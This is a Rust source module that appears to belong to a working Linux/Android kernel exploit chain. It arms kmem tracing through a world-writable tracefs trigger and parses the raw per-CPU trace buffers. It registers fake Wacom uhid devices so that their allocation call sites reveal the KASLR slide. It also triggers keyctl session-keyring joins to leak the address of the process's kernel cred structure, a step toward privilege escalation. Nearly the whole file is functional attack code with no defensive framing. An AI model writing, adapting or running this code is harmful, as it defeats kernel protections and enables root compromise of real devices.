//! kmem raw-trace acquisition and slide discovery.
//!
//! Facts ported from the proven 99491 chain on this build:
//!   - arm through the world-writable events/kmem/rss_stat/trigger;
//!   - per_cpu/cpuX/trace_pipe_raw ring: each 4 KiB page holds a commit
//!     word at +8 and entries after a 16-byte header; entries are
//!     zero-terminated padding to the next page;
//!   - entry layout (p = entry + 4): common_type/pid at p+0/p+4,
//!     kmalloc: call_site p+8, ptr p+16, bytes_req p+24, bytes_alloc p+32;
//!     kmem_cache_alloc: NUL-terminated name string at p+24, req p+32.
//!
//! Slide: the `hid_allocate_device` kmalloc (req 0x1eb0) reports its
//! return address inside hid_allocate_device; the link return address is
//! known (profile::HID_ALLOC_SITE), so the 2 MiB-aligned delta is KASLR.

use crate::profile as P;
use std::ffi::c_long;
use crate::uhid::{self, Dev, Event};
use std::fs;
use std::io::Read;
use std::os::unix::fs::OpenOptionsExt;
use std::path::PathBuf;
use std::sync::OnceLock;

const O_NONBLOCK: i32 = 0o4000;
const TR_CANDIDATES: [&str; 2] = ["/sys/kernel/tracing", "/sys/kernel/debug/tracing"];

fn tr() -> &'static PathBuf {
    static T: OnceLock<PathBuf> = OnceLock::new();
    T.get_or_init(|| {
        for c in TR_CANDIDATES {
            let p = PathBuf::from(c);
            if p.join("events").exists() {
                return p;
            }
        }
        PathBuf::from(TR_CANDIDATES[0])
    })
}

pub fn wr(rel: &str, v: &str) -> std::io::Result<()> {
    fs::write(tr().join(rel), v)
}

pub fn rd(rel: &str) -> String {
    fs::read_to_string(tr().join(rel)).unwrap_or_default()
}

// Per-build static ftrace event ids (same kernel build): kmem_cache_alloc
// carries a long record (name string) and this id; kmalloc-style records
// are recognised by layout/len exactly like the 99491 parser.
const CACHE_TYPE: u16 = 0x13a;

fn kick() {
    // fault a few MiB so kmalloc events land in the trace
    let n = 4 << 20;
    let mut v = vec![0u8; n];
    for i in (0..n).step_by(4096) {
        v[i] = 1;
    }
}

fn warm_exec() {
    let _ = std::process::Command::new("/system/bin/true").status();
}

pub fn arm() -> Result<(), String> {
    let _ = wr("tracing_on", "0");
    let _ = wr("buffer_size_kb", "16384");
    let _ = wr("trace", "");
    let trig = "events/kmem/rss_stat/trigger";
    let _ = wr(trig, "!enable_event:kmem:kmem_cache_alloc\n");
    let _ = wr(trig, "!enable_event:kmem:kmalloc\n");
    let _ = wr(trig, "!enable_event:kmem:kmalloc_node\n");
    let _ = wr(trig, "!enable_event:kmem:kmem_cache_alloc_node\n");
    let _ = wr(trig, "!disable_event:kmem:kmem_cache_alloc\n");
    let _ = wr(trig, "!disable_event:kmem:kmalloc\n");
    let _ = wr(trig, "enable_event:kmem:kmem_cache_alloc\n");
    let _ = wr(trig, "enable_event:kmem:kmalloc\n");
    let _ = wr(trig, "enable_event:kmem:kmalloc_node\n");
    let _ = wr(trig, "enable_event:kmem:kmem_cache_alloc_node\n");
    let _ = wr(trig, "enable_event:kmem:kmem_cache_free\n");
    let _ = wr(trig, "enable_event:kmem:kfree\n");
    if std::env::var("P3_ARMED").ok().as_deref() == Some("1") {
        // The leading session already proved the kmem events fire; skip the
        // kick/warm handshake (saves ~150ms per later session).
        let _ = wr("events/kmem/rss_stat/enable", "1");
        let _ = wr("tracing_on", "1");
        return Ok(());
    }
    for _ in 0..6 {
        let _ = wr("events/kmem/rss_stat/enable", "1");
        let _ = wr("tracing_on", "1");
        kick();
        warm_exec();
        std::thread::sleep(std::time::Duration::from_millis(2));
        let text = rd("trace");
        let _ = wr("tracing_on", "0");
        if text.contains("kmem_cache_alloc:") {
            let _ = wr("tracing_on", "1");
            return Ok(());
        }
    }
    Err("kmem events did not appear".into())
}

pub struct Rec {
    pub cpu: usize,
    pub pid: u32,
    pub call_site: u64,
    pub ptr: u64,
    /// bytes_req (payload length); 0 on free records
    pub req: u64,
    /// bytes_alloc (cache object size); 0 on free records
    pub alloc: u64,
}

/// Generic kmem record parser (reference-proven): every data entry with a
/// payload of at least 28 bytes carries {pid, call_site, ptr}; entries of at
/// least 40 bytes also carry {bytes_req, bytes_alloc}.  Free records come
/// out as req == 0 && alloc == 0.  No event-type ids involved: this kernel's
/// devres allocations are ordinary kmalloc events and my earlier etype
/// whitelist silently dropped them.
fn parse_page(buf: &[u8], base: usize, cpu: usize, out: &mut Vec<Rec>) {
    if base + 16 > buf.len() {
        return;
    }
    let u32at = |o: usize| u32::from_le_bytes(buf[o..o + 4].try_into().unwrap());
    let u64at = |o: usize| u64::from_le_bytes(buf[o..o + 8].try_into().unwrap());
    let commit = u64at(base + 8) as usize;
    let mut o = base + 16;
    let end = (base + 16 + commit).min(base + 4096).min(buf.len());
    while o + 4 <= end {
        let hdr = u32at(o);
        let tl = (hdr & 31) as usize;
        let td = hdr >> 5;
        let mut data = false;
        let total;
        if tl == 29 {
            if td == 0 || o + 8 > end {
                break;
            }
            total = 4 + u32at(o + 4) as usize;
        } else if tl == 30 || tl == 31 {
            total = 8;
        } else if tl == 0 {
            if o + 8 > end {
                break;
            }
            total = 4 + u32at(o + 4) as usize;
            data = true;
        } else {
            total = 4 + tl * 4;
            data = true;
        }
        let p = o + if tl == 0 { 8 } else { 4 };
        let payload_end = o + total;
        if data && total >= 28 && p + 24 <= payload_end && p + 24 <= end {
            let pid = u32at(p + 4);
            let site = u64at(p + 8);
            let ptr = u64at(p + 16);
            let (req, alloc) = if p + 40 <= payload_end && p + 40 <= end {
                (u64at(p + 24), u64at(p + 32))
            } else {
                (0, 0)
            };
            out.push(Rec { cpu, pid, call_site: site, ptr, req, alloc });
        }
        if total < 4 {
            break;
        }
        o += total;
    }
}

fn scan_cpu(cpu: usize) -> Vec<Rec> {
    let mut out = Vec::new();
    let mut page = vec![0u8; 4096];
    let path = tr().join(format!("per_cpu/cpu{cpu}/trace_pipe_raw"));
    let mut f = match fs::OpenOptions::new()
        .read(true)
        .custom_flags(O_NONBLOCK)
        .open(&path)
    {
        Ok(f) => f,
        Err(_) => return out,
    };
    // read whole 4 KiB pages, mirroring the reference reader
    let mut buf = vec![0u8; 65536];
    let mut all: Vec<u8> = Vec::with_capacity(64 << 10);
    loop {
        match f.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => {
                all.extend_from_slice(&buf[..n]);
                if all.len() > (16 << 20) {
                    break;
                }
            }
            Err(_) => break,
        }
    }
    let _ = &mut page;
    let mut base = 0;
    while base + 4096 <= all.len() {
        parse_page(&all, base, cpu, &mut out);
        base += 4096;
    }
    out
}

pub fn scan() -> Vec<Rec> {
    let mut out = Vec::new();
    for cpu in 0..16 {
        out.extend(scan_cpu(cpu));
    }
    out
}

pub fn scan_cpu0() -> Vec<Rec> {
    scan_cpu(0)
}

static SLIDE: OnceLock<Option<u64>> = OnceLock::new();

pub fn set_slide(v: u64) {
    let _ = SLIDE.set(Some(v));
}

pub fn current_slide() -> Option<u64> {
    *SLIDE.get()?
}

fn make_pair() -> Result<(Dev, Dev), String> {
    let mut pad = Dev::open().map_err(|e| e.to_string())?;
    let mut pen = Dev::open().map_err(|e| e.to_string())?;
    pad.send(&Event::create2(
        "p3d-pad",
        "p3d/input0",
        "",
        &crate::hid::bamboo_pad_descriptor(),
        uhid::BUS_USB,
        uhid::VENDOR_WACOM,
        uhid::PID_BAMBOO_PAD,
        0x0100,
        0,
    ))
    .map_err(|e| e.to_string())?;
    pen.send(&Event::create2(
        "p3d-pen",
        "p3d/input1",
        "",
        &crate::hid::bamboo_pen_descriptor(),
        uhid::BUS_USB,
        uhid::VENDOR_WACOM,
        uhid::PID_BAMBOO_PEN,
        0x0100,
        0,
    ))
    .map_err(|e| e.to_string())?;
    Ok((pad, pen))
}

pub fn stage_slide() -> bool {
    let mode = std::env::var("P3_SLIDE").unwrap_or_else(|_| "trace".into());
    if mode != "trace" {
        eprintln!("[-] unsupported P3_SLIDE={mode} (oob lands with the leak port)");
        return false;
    }
    println!("[t] tracefs={}", tr().display());
    if let Err(e) = arm() {
        eprintln!("[-] arm: {e}");
        return false;
    }
    let me = std::process::id();
    let _pair = match make_pair() {
        Ok(p) => p,
        Err(e) => {
            eprintln!("[-] pair: {e}");
            return false;
        }
    };
    // Poll instead of a fixed 150ms window: the hid allocations land as
    // soon as the pair's probe runs, and a long open window only floods the
    // ring with system kmem records.
    let mut recs = Vec::new();
    for attempt in 0..6u32 {
        std::thread::sleep(std::time::Duration::from_millis(if attempt == 0 { 12 } else { 8 }));
        let _ = wr("tracing_on", "0");
        recs = scan();
        let hit = recs
            .iter()
            .filter(|r| r.pid == me && r.req == P::HID_DEVICE_ALLOC_REQ as u64)
            .count();
        if hit > 0 {
            break;
        }
        let _ = wr("tracing_on", "1");
    }
    let still_on = rd("tracing_on");
    if still_on.trim() == "1" {
        let _ = wr("tracing_on", "0");
    }
    let mine: Vec<&Rec> = recs.iter().filter(|r| r.pid == me).collect();
    println!("[t] records={} mine={}", recs.len(), mine.len());
    if std::env::var("P3_DEBUG").is_ok() {
        let mut seen = std::collections::BTreeMap::new();
        for r in mine.iter().take(400) {
            *seen.entry(r.req).or_insert(0u32) += 1;
        }
        println!("[t] my req histogram: {seen:?}");
        for r in mine.iter().take(6) {
            println!("[t] my rec req={:#x} site={:#x} ptr={:#x}", r.req, r.call_site, r.ptr);
        }
        for r in mine.iter().filter(|r| r.req == P::HID_DEVICE_ALLOC_REQ as u64) {
            let d = r.call_site.wrapping_sub(P::HID_ALLOC_SITE);
            println!(
                "[t] hid rec site={:#x} delta={:#x} align_ok={}",
                r.call_site,
                d,
                d % P::SLIDE_ALIGN == 0
            );
        }
    }
    let mut slides = Vec::new();
    for r in recs.iter().filter(|r| r.pid == me && r.req == P::HID_DEVICE_ALLOC_REQ as u64) {
        if r.call_site >= P::HID_ALLOC_SITE {
            let d = r.call_site - P::HID_ALLOC_SITE;
            if d % P::SLIDE_ALIGN == 0 && d < (1u64 << 40) {
                slides.push((d, r.ptr));
            }
        }
    }
    slides.dedup();
    println!("[t] candidates: {:?}", &slides[..slides.len().min(4)]);
    match slides.first() {
        Some(&(slide, ptr)) => {
            println!("[+] slide={slide:#x} first hid_device={ptr:#x}");
            set_slide(slide);
            true
        }
        None => {
            eprintln!("[-] no hid_allocate_device records for this pid");
            false
        }
    }
}

extern "C" {
    fn syscall(num: c_long, ...) -> c_long;
}

const SYS_KEYCTL: c_long = 219; // arm64
const KEYCTL_JOIN_SESSION_KEYRING: c_long = 1;

static CRED: OnceLock<Option<u64>> = OnceLock::new();

pub fn current_cred() -> Option<u64> {
    *CRED.get()?
}

/// Leak the committed cred: joining a session keyring runs prepare_creds;
/// its record is recognised by the return-site low 21 bits and the cred
/// request range (facts proven on this build by the 99491 chain).
pub fn stage_leak() -> bool {
    match leak_cred() {
        Some(cred) => {
            println!("[+] cred={cred:#x}");
            true
        }
        None => false,
    }
}

/// Fire the keyctl syscall only: the prepare_creds allocation lands inside
/// the caller's current trace window (reference credleak flow).
pub fn trigger_cred_alloc() {
    unsafe {
        syscall(SYS_KEYCTL, KEYCTL_JOIN_SESSION_KEYRING, 0 as c_long);
    }
}

/// keyctl JOIN_SESSION_KEYRING -> prepare_creds -> leak the fresh cred from
/// the kmem trace.  Also arms the trace.
pub fn leak_cred() -> Option<u64> {
    if let Err(e) = arm() {
        eprintln!("[-] arm: {e}");
        return None;
    }
    let me = std::process::id();
    let mut found: Option<u64> = None;
    for _ in 0..3 {
        let rc = unsafe { syscall(SYS_KEYCTL, KEYCTL_JOIN_SESSION_KEYRING, 0 as c_long) };
        if rc < 0 {
            eprintln!("[-] keyctl join rc={rc}");
        }
        std::thread::sleep(std::time::Duration::from_millis(25));
        let _ = wr("tracing_on", "0");
        let recs = scan();
        let before = found;
        for r in recs.iter().filter(|r| r.pid == me) {
            let low = (r.call_site & 0x1f_ffff) as u32;
            if low as u64 == P::CRED_SITE_LOW21 && (0x80..=0x100).contains(&r.req) {
                found = Some(r.ptr);
            }
        }
        let _ = wr("tracing_on", "1");
        if found != before && found.is_some() {
            break;
        }
    }
    match found {
        Some(cred) => {
            let _ = CRED.set(Some(cred));
            Some(cred)
        }
        None => {
            eprintln!("[-] no cred record (site low21 {:#x})", P::CRED_SITE_LOW21);
            None
        }
    }
}

/// Clear the ring buffer (keep events armed).
pub fn reset() {
    let _ = wr("trace", "");
}

/// Debug: every entry whose u64 at p+16 equals `want` (any event type).
pub fn scan_ptr(want: u64) -> Vec<(u16, u64, u64)> {
    let mut out = Vec::new();
    let mut page = vec![0u8; 4096];
    for cpu in 0..16 {
        let path = tr().join(format!("per_cpu/cpu{cpu}/trace_pipe_raw"));
        let mut f = match fs::OpenOptions::new()
            .read(true)
            .custom_flags(O_NONBLOCK)
            .open(&path)
        {
            Ok(f) => f,
            Err(_) => continue,
        };
        loop {
            match f.read(&mut page) {
                Ok(n) if n == page.len() => {}
                _ => break,
            }
            let u32at = |o: usize| u32::from_le_bytes(page[o..o + 4].try_into().unwrap());
            let u64at = |o: usize| u64::from_le_bytes(page[o..o + 8].try_into().unwrap());
            let commit = u64at(8) as usize;
            let mut o = 16usize;
            let end = (16 + commit).min(page.len());
            while o + 4 <= end {
                if o + 8 > page.len() {
                    break;
                }
                let hdr = u32at(o);
                let tl = hdr & 31;
                let total = if tl == 29 {
                    if hdr >> 5 == 0 { break; }
                    4 + u32at(o + 4) as usize
                } else if tl == 30 || tl == 31 {
                    8
                } else if tl == 0 {
                    4 + u32at(o + 4) as usize
                } else {
                    4 + (tl as usize) * 4
                };
                if total < 8 || o + total > end {
                    break;
                }
                let p = o + if tl == 0 { 8 } else { 4 };
                let elen = total - (p - o);
                if elen >= 24 && u64at(p + 16) == want {
                    let etype = (u64at(p) & 0xffff) as u16;
                    out.push((etype, u64at(p + 8), elen as u64));
                }
                o += total;
            }
        }
    }
    out
}

/// Debug: histogram of (etype, elen) for every entry (any type).
pub fn scan_type_hist() -> Vec<((u16, usize), usize)> {
    use std::collections::BTreeMap;
    let mut h: BTreeMap<(u16, usize), usize> = BTreeMap::new();
    let mut page = vec![0u8; 4096];
    for cpu in 0..16 {
        let path = tr().join(format!("per_cpu/cpu{cpu}/trace_pipe_raw"));
        let mut f = match fs::OpenOptions::new()
            .read(true)
            .custom_flags(O_NONBLOCK)
            .open(&path)
        {
            Ok(f) => f,
            Err(_) => continue,
        };
        loop {
            match f.read(&mut page) {
                Ok(n) if n == page.len() => {}
                _ => break,
            }
            let u32at = |o: usize| u32::from_le_bytes(page[o..o + 4].try_into().unwrap());
            let u64at = |o: usize| u64::from_le_bytes(page[o..o + 8].try_into().unwrap());
            let commit = u64at(8) as usize;
            let mut o = 16usize;
            let end = (16 + commit).min(page.len());
            while o + 4 <= end {
                if o + 8 > page.len() {
                    break;
                }
                let hdr = u32at(o);
                let tl = hdr & 31;
                let total = if tl == 29 {
                    if hdr >> 5 == 0 { break; }
                    4 + u32at(o + 4) as usize
                } else if tl == 30 || tl == 31 {
                    8
                } else if tl == 0 {
                    4 + u32at(o + 4) as usize
                } else {
                    4 + (tl as usize) * 4
                };
                if total < 8 || o + total > end {
                    break;
                }
                let p = o + if tl == 0 { 8 } else { 4 };
                let elen = total - (p - o);
                let etype = (u64at(p) & 0xffff) as u16;
                *h.entry((etype, elen)).or_default() += 1;
                o += total;
            }
        }
    }
    h.into_iter().collect()
}
